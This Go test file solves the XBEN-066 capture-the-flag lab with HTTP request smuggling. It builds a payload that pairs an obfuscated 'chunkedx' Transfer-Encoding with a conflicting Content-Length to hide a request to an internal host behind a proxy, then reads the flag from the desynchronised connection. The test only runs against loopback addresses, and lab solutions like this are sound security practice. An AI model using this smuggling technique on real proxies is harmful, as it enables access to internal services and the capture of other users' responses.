// Package xben066 solves the XBEN-066 lab with a sequence.
package xben066

import (
	"context"
	"fmt"
	"net"
	"os"
	"regexp"
	"strconv"
	"testing"
	"time"

	"github.com/JoshuaMart/voight/engine"
)

var flag = regexp.MustCompile(`FLAG\{[^}]+\}`)

// mitmproxy takes "chunkedx" for chunked and sends the body on as a chunk.
// HAProxy does not, and stops at Content-Length: right after the size line. It
// reads the data of the chunk as a second request, for a host that only it can
// reach, and the next request of the connection gets the answer.
func smuggle() []byte {
	// The length swallows the end of the chunk and the last chunk.
	const end = "\r\n0\r\n\r\n"
	hidden := engine.BuildRequest("GET", "/devices/flag/status", []engine.Field{
		{Name: "Host", Value: "internal.router"},
		{Name: "Content-Length", Value: strconv.Itoa(len(end))},
	}, nil)
	size := fmt.Sprintf("%x\r\n", len(hidden))
	return engine.BuildRequest("POST", "/login", []engine.Field{
		{Name: "Host", Value: "lab"},
		{Name: "Content-Length", Value: strconv.Itoa(len(size))},
		{Name: "Transfer-Encoding", Value: "chunkedx"},
	}, []byte(size+string(hidden)+end))
}

func TestSolve(t *testing.T) {
	address := os.Getenv("XBEN_066_ADDR")
	if address == "" {
		t.Skip("XBEN_066_ADDR is not set, see README.md")
	}
	host, port, err := net.SplitHostPort(address)
	if err != nil {
		t.Fatal(err)
	}
	number, err := strconv.Atoi(port)
	if err != nil {
		t.Fatal(err)
	}
	if ip := net.ParseIP(host); host != "localhost" && !ip.IsLoopback() {
		t.Fatalf("%s is not on this machine", host)
	}
	follow := engine.BuildRequest("GET", "/login", []engine.Field{{Name: "Host", Value: "lab"}}, nil)
	sequence := engine.Sequence{
		Target: engine.Target{Scheme: engine.SchemeHTTP, Host: host, Port: number},
		Connections: []engine.Connection{{ID: "attack", Steps: []engine.Step{
			engine.Send{Data: smuggle()},
			engine.Sleep{Duration: 500 * time.Millisecond},
			engine.Send{Data: follow},
			engine.Read{Responses: 2, Timeout: 5 * time.Second},
		}}},
	}
	// The proxies share their connections to the servers behind them, so that the
	// answer may go to another client, such as a health check.
	for attempt := 1; attempt <= 5; attempt++ {
		result, err := engine.Run(context.Background(), new(net.Dialer).DialContext, sequence)
		if err != nil {
			t.Fatal(err)
		}
		c := result.Connection("attack")
		for i, e := range c.Exchanges {
			if e.Response == nil {
				continue
			}
			t.Logf("attempt %d, response %d: %d, %d bytes", attempt, i+1, e.Response.Status, len(e.Response.Raw))
			found := flag.Find(e.Response.Content())
			if found == nil {
				continue
			}
			if !e.Assumed {
				t.Error("a pair on a desynchronized connection is taken as certain")
			}
			t.Logf("attempt %d, response %d holds %s", attempt, i+1, found)
			return
		}
		t.Logf("attempt %d: no flag, the read ended with %q", attempt, c.Steps[3].Outcome)
	}
	t.Fatal("no flag")
}
